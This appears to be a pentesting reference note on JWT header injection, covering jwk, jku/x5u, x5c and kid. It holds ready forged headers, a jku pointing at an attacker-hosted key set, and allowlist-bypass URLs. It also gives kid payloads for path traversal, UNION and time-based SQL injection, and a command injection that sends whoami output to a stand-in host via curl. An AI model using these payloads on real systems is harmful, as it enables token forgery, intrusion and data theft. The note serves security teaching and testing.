# JOSE header-parameter injection: jwk, jku, x5u, x5c, kid

The header tells the server which key to verify with. If the server trusts these attacker-controlled
hints, you choose the key and sign with the matching private key (or exploit the lookup).

## jwk (embedded public key)
The server reads the public key from the token's own `jwk` header. Generate your RSA key pair, embed your
public key in `jwk`, sign the token with your private key.
```
{"kid":"<your-kid>","typ":"JWT","alg":"RS256",
 "jwk":{"kty":"RSA","e":"AQAB","kid":"<your-kid>","n":"<your-modulus>"}}
```
Burp JWT Editor: generate an RSA key, edit the payload, Attack -> Embedded JWK (it also sets the matching
`kid`). Manually, make the header `kid` match the embedded key's `kid`. PortSwigger PRACTITIONER "jwk
header injection"; real CVE-2018-0114.

## jku / x5u (fetched key set / cert URL)
The server fetches the key set from the token's `jku` (JWKS) or cert chain from `x5u`. Host your own JWK
Set with your public key under a chosen `kid`, point `jku` at it, sign with your private key:
```
{"alg":"RS256","jku":"https://attacker.example/.well-known/jwks.json","kid":"atk1"}
# https://attacker.example/.well-known/jwks.json -> {"keys":[{"kty":"RSA","kid":"atk1","e":"AQAB","n":"..."}]}
```
Watch your server log for the fetch, this is also an SSRF oracle (point `jku`/`x5u` at internal hosts ->
see `ssrf`). PortSwigger PRACTITIONER "jku header injection".

Host-allowlist bypass (when the server insists the URL is on a trusted domain), all drawn from SSRF URL-
parsing tricks:
- `https://trusted.com.attacker.example/jwks.json`  (subdomain confusion)
- `https://trusted.com@attacker.example/jwks.json`  (userinfo)
- `https://attacker.example/#@trusted.com/` / `?x=trusted.com`  (fragment/param)
- an open redirect or SSRF on the trusted host that serves your content
- HTTP parameter pollution
The "dangerous variant" is pointing `jku` at an SSRF/open-redirect on a trusted host so it passes a naive
"must be our domain" check while still returning attacker-controlled keys.

## x5c (embedded certificate chain)
Inject a self-signed X.509 certificate into `x5c` and sign with its private key, analogous to `jwk`.
X.509 parsing complexity has its own CVEs (CVE-2017-2800, CVE-2018-2633).

## kid as an injection sink
`kid` is an arbitrary developer-chosen string used to look up the key. If it reaches an unsafe lookup:
- Path traversal to an empty/predictable file -> empty or known secret (see
  `signature-bypass-and-weak-secrets.md`): `{"alg":"HS256","kid":"../../../../dev/null"}`.
- SQL injection in the key-lookup query (-> `sqli`): make the query return a key you choose, then sign
  HS256 with it:
  ```
  SELECT secret_key FROM signing_keys WHERE kid='<kid>'
  kid = x' UNION SELECT 'known_secret'-- -        # query returns 'known_secret'
  ```
  Time-based blind variant to confirm: `kid = k1'; WAITFOR DELAY '0:0:5'-- -`.
- OS command injection in the lookup (-> `os-command-injection`):
  `{"kid":"k1|curl https://you.example/$(whoami)"}`.
Keep SQLi/OS payloads non-destructive and in authorized scope.

## cty (content-type) pivot
Not a key selector, but once you can forge/bypass the signature, injecting `cty: text/xml` or
`cty: application/x-java-serialized-object` may route the payload into an XML or deserialization parser
(-> `xxe` / `insecure-deserialization`).

## General principle
A cryptographically valid signature proves only that whoever made the token also chose the key. If the
attacker chose the key (jwk/jku/x5c) or the lookup is injectable (kid), "valid signature" means nothing.
The server must bind verification to a pre-registered key set, never to the token's own hints.
